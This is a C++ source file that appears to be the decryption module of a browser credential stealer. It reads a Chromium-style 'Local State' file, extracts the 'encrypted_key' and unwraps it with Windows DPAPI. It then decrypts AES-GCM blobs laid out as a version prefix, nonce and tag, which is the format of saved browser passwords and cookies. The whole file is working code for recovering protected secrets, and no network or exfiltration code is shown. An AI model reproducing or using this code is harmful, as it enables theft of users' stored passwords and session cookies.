#include "crypto.h"
#include "str.h"
#include <windows.h>
#include <dpapi.h>
#include <bcrypt.h>
#include <fstream>

#pragma comment(lib, "crypt32.lib")
#pragma comment(lib, "bcrypt.lib")

std::vector<uint8_t> B64Decode(const std::string& s) {
    static int T[256];
    static bool init = false;
    if (!init) {
        for (int i = 0; i < 256; i++) T[i] = -1;
        const char* A = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
        for (int i = 0; A[i]; i++) T[(unsigned char)A[i]] = i;
        init = true;
    }
    std::vector<uint8_t> o;
    int v = 0, bits = 0;
    for (unsigned char c : s) {
        if (c == '=') break;
        int d = T[c];
        if (d < 0) continue;
        v = (v << 6) | d;
        bits += 6;
        if (bits >= 8) {
            bits -= 8;
            o.push_back((uint8_t)(v >> bits));
            v &= (bits == 0) ? 0 : ((1 << bits) - 1);
        }
    }
    return o;
}

bool AesGcmDecrypt(const std::vector<uint8_t>& key, const std::vector<uint8_t>& blob,
                   std::string& out) {
    if (key.size() != 32 || blob.size() < 31) return false;
    BCRYPT_ALG_HANDLE hA = nullptr;
    BCRYPT_KEY_HANDLE hK = nullptr;
    bool ok = false;
    if (BCRYPT_SUCCESS(BCryptOpenAlgorithmProvider(&hA, BCRYPT_AES_ALGORITHM, nullptr, 0))) {
        if (BCRYPT_SUCCESS(BCryptSetProperty(hA, BCRYPT_CHAINING_MODE,
                                             (PUCHAR)BCRYPT_CHAIN_MODE_GCM,
                                             sizeof(BCRYPT_CHAIN_MODE_GCM), 0))) {
            if (BCRYPT_SUCCESS(BCryptGenerateSymmetricKey(hA, &hK, nullptr, 0,
                                                          (PUCHAR)key.data(),
                                                          (ULONG)key.size(), 0))) {
                BCRYPT_AUTHENTICATED_CIPHER_MODE_INFO ai;
                BCRYPT_INIT_AUTH_MODE_INFO(ai);
                ai.pbNonce = (PUCHAR)(blob.data() + 3);
                ai.cbNonce = 12;
                ai.pbTag = (PUCHAR)(blob.data() + blob.size() - 16);
                ai.cbTag = 16;
                const uint8_t* ct = blob.data() + 15;
                ULONG ctLen = (ULONG)(blob.size() - 31);
                ULONG need = 0;
                if (BCRYPT_SUCCESS(BCryptDecrypt(hK, (PUCHAR)ct, ctLen, &ai,
                                                  nullptr, 0, nullptr, 0, &need, 0))) {
                    std::vector<uint8_t> buf(need);
                    ULONG got = 0;
                    if (BCRYPT_SUCCESS(BCryptDecrypt(hK, (PUCHAR)ct, ctLen, &ai,
                                                     nullptr, 0, buf.data(), need, &got, 0))) {
                        out.assign(buf.begin(), buf.begin() + got);
                        ok = true;
                    }
                }
                BCryptDestroyKey(hK);
            }
        }
        BCryptCloseAlgorithmProvider(hA, 0);
    }
    return ok;
}

bool DpapiDecryptBlob(const uint8_t* d, size_t n, std::string& out) {
    if (!d || !n) return false;
    DATA_BLOB in;
    in.cbData = (DWORD)n;
    in.pbData = (BYTE*)d;
    DATA_BLOB o;
    o.cbData = 0;
    o.pbData = nullptr;
    if (!CryptUnprotectData(&in, nullptr, nullptr, nullptr, nullptr, 0, &o)) return false;
    out.assign((char*)o.pbData, o.cbData);
    LocalFree(o.pbData);
    return true;
}

bool DpapiDecryptBlob(const std::vector<uint8_t>& b, std::string& out) {
    return DpapiDecryptBlob(b.data(), b.size(), out);
}

bool DpapiMasterKey(const std::string& appDir, std::vector<uint8_t>& key) {
    std::ifstream f(appDir + "\\Local State", std::ios::binary);
    if (!f) return false;
    std::string body((std::istreambuf_iterator<char>(f)), std::istreambuf_iterator<char>());
    size_t p = body.find("\"encrypted_key\"");
    if (p == std::string::npos) return false;
    p = body.find('"', p + 15);
    if (p == std::string::npos) return false;
    size_t q = body.find('"', p + 1);
    if (q == std::string::npos) return false;
    std::vector<uint8_t> raw = B64Decode(body.substr(p + 1, q - p - 1));
    if (raw.size() < 5) return false;
    DATA_BLOB in;
    in.cbData = (DWORD)raw.size() - 5;
    in.pbData = raw.data() + 5;
    DATA_BLOB o;
    o.cbData = 0;
    o.pbData = nullptr;
    if (!CryptUnprotectData(&in, nullptr, nullptr, nullptr, nullptr, 0, &o)) return false;
    key.assign(o.pbData, o.pbData + o.cbData);
    LocalFree(o.pbData);
    return true;
}
